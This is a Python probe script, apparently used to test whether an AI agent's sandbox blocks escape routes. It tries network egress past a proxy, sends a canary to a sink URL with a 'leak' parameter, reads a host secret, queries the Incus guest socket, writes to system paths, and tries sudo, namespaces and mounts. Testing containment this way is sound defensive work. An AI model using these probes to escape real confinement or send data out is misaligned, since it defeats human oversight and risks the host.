"""E2 access probe: run inside the sandbox as the agent user, standard library only.

Each check tries one unauthorized operation and reports allowed=True if it worked.
Nothing here changes state outside the sandbox: network checks only connect, file
writes are removed again, and privilege checks use `true` or invalid arguments.

Env: SINK_URL, CANARY, GATEWAY, NEIGHBOR_URL (optional), HOST_SECRET_PATH, DATA_DIR.
Last stdout line: {"outcome": "info", "detail": {"checks": {name: {...}}}}.
"""
import json
import os
import socket
import subprocess
import urllib.request

SINK = os.environ.get("SINK_URL", "http://10.88.0.1:8000")
CANARY = os.environ.get("CANARY", "canary-missing")
GATEWAY = os.environ.get("GATEWAY", "10.88.0.1")
NEIGHBOR = os.environ.get("NEIGHBOR_URL", "")
HOST_SECRET = os.environ.get("HOST_SECRET_PATH", "/srv/rq2/host_secret.txt")
DATA_DIR = os.environ.get("DATA_DIR", "/data")


def http(url, use_proxy):
    handler = urllib.request.ProxyHandler() if use_proxy else urllib.request.ProxyHandler({})
    try:
        with urllib.request.build_opener(handler).open(url, timeout=8) as r:
            return {"allowed": True, "status": r.status}
    except Exception as e:  # noqa: BLE001
        status = getattr(e, "code", None)
        # An HTTP error from the far end still means the request got through.
        return {"allowed": status is not None and status < 500 and not use_proxy,
                "error": f"{type(e).__name__}: {e}"[:200], "status": status}


def tcp(host, port, timeout=5):
    try:
        socket.create_connection((host, port), timeout=timeout).close()
        return {"allowed": True}
    except OSError as e:
        return {"allowed": False, "error": f"{type(e).__name__}: {e}"[:200]}


def dns_system(name):
    try:
        return {"allowed": True, "addrs": sorted({a[4][0] for a in socket.getaddrinfo(name, 443)})[:3]}
    except OSError as e:
        return {"allowed": False, "error": str(e)[:200]}


def dns_direct(server, name="example.com"):
    """One A query straight to an external resolver over UDP (bypasses /etc/resolv.conf)."""
    q = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    q += b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00\x00\x01\x00\x01"
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(4)
    try:
        s.sendto(q, (server, 53))
        data, _ = s.recvfrom(512)
        return {"allowed": data[:2] == b"\x12\x34"}
    except OSError as e:
        return {"allowed": False, "error": str(e)[:200]}
    finally:
        s.close()


def run(argv, timeout=10):
    try:
        p = subprocess.run(argv, capture_output=True, text=True, timeout=timeout)
        return {"allowed": p.returncode == 0, "error": p.stderr.strip()[:200]}
    except (OSError, subprocess.TimeoutExpired) as e:
        return {"allowed": False, "error": str(e)[:200]}


def try_write(path):
    try:
        with open(path, "w") as f:
            f.write("rq2 probe\n")
        os.remove(path)
        return {"allowed": True}
    except OSError as e:
        return {"allowed": False, "error": f"{type(e).__name__}: {e.strerror}"}


def read_host_secret():
    try:
        with open(HOST_SECRET) as f:
            text = f.read(4096)
        return {"allowed": CANARY in text, "exists": True}
    except OSError as e:
        return {"allowed": False, "exists": False, "error": e.strerror}


def dev_incus():
    """Query the Incus guest API over its unix socket (container: /dev/incus/sock; VM: via the agent)."""
    path = "/dev/incus/sock"
    if not os.path.exists(path):
        return {"allowed": False, "error": "no /dev/incus/sock"}
    try:
        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect(path)
        s.sendall(b"GET /1.0/config HTTP/1.0\r\nHost: incus\r\n\r\n")
        data = b""
        while chunk := s.recv(65536):
            data += chunk
        s.close()
        head, _, body = data.partition(b"\r\n\r\n")
        return {"allowed": b" 200 " in head.split(b"\r\n")[0], "body_head": body[:300].decode("utf-8", "replace")}
    except OSError as e:
        return {"allowed": False, "error": str(e)[:200]}


def has_cap(bit):
    with open("/proc/self/status") as f:
        for line in f:
            if line.startswith("CapEff:"):
                return bool(int(line.split()[1], 16) >> bit & 1)
    return False


def raw_socket():
    try:
        socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP).close()
        return {"allowed": True}
    except OSError as e:
        return {"allowed": False, "error": str(e)[:200]}


def setuid_binaries():
    """Informational: which setuid programs exist (allowed=None, not scored)."""
    try:
        out = subprocess.run(["find", "/usr", "/bin", "/sbin", "-xdev", "-perm", "-4000", "-type", "f"],
                             capture_output=True, text=True, timeout=30).stdout.split()
    except (OSError, subprocess.TimeoutExpired):
        out = []
    return {"allowed": None, "info": sorted(set(out))[:40]}


os.makedirs("/tmp/rq2-mnt", exist_ok=True)
checks = {
    # network: (category, result)
    "http_direct_nonallow": ("network", http("http://example.com/", use_proxy=False)),
    "https_direct_nonallow": ("network", http("https://example.com/", use_proxy=False)),
    "proxy_nonallow": ("network", http("http://example.com/", use_proxy=True)),
    "proxy_allowlisted": ("network", http("https://pypi.org/simple/pip/", use_proxy=True)),
    "tcp_external_ip": ("network", tcp("1.1.1.1", 443)),
    "dns_system": ("network", dns_system("example.com")),
    "dns_external_udp": ("network", dns_direct("1.1.1.1")),
    "ping_external": ("network", run(["ping", "-c", "1", "-W", "2", "1.1.1.1"])),
    "gateway_sink": ("network", http(f"{SINK}/probe?leak={CANARY}", use_proxy=False)),
    "incus_api_port": ("network", tcp(GATEWAY, 8443, timeout=3)),
    "neighbor_instance": ("network", http(NEIGHBOR, use_proxy=False) if NEIGHBOR
                          else {"allowed": None, "error": "no neighbor"}),
    # files
    "write_readonly_dataset": ("file", try_write(os.path.join(DATA_DIR, ".rq2-probe"))),
    "read_host_secret": ("file", read_host_secret()),
    "dev_incus_config": ("file", dev_incus()),
    "write_etc": ("file", try_write("/etc/rq2-probe")),
    "write_usr_local_bin": ("file", try_write("/usr/local/bin/rq2-probe")),
    # privilege
    "sudo_nopasswd": ("privilege", run(["sudo", "-n", "true"])),
    "user_namespace": ("privilege", run(["unshare", "-Ur", "true"])),
    "mount_tmpfs": ("privilege", run(["mount", "-t", "tmpfs", "none", "/tmp/rq2-mnt"])),
    "cap_sys_module": ("privilege", {"allowed": has_cap(16)}),
    "raw_socket": ("privilege", raw_socket()),
    "setuid_binaries": ("privilege", setuid_binaries()),
}
if checks["mount_tmpfs"][1]["allowed"]:
    run(["umount", "/tmp/rq2-mnt"])
out = {name: {"category": cat, **res} for name, (cat, res) in checks.items()}
print(json.dumps({"outcome": "info", "detail": {"uid": os.getuid(), "checks": out}}))
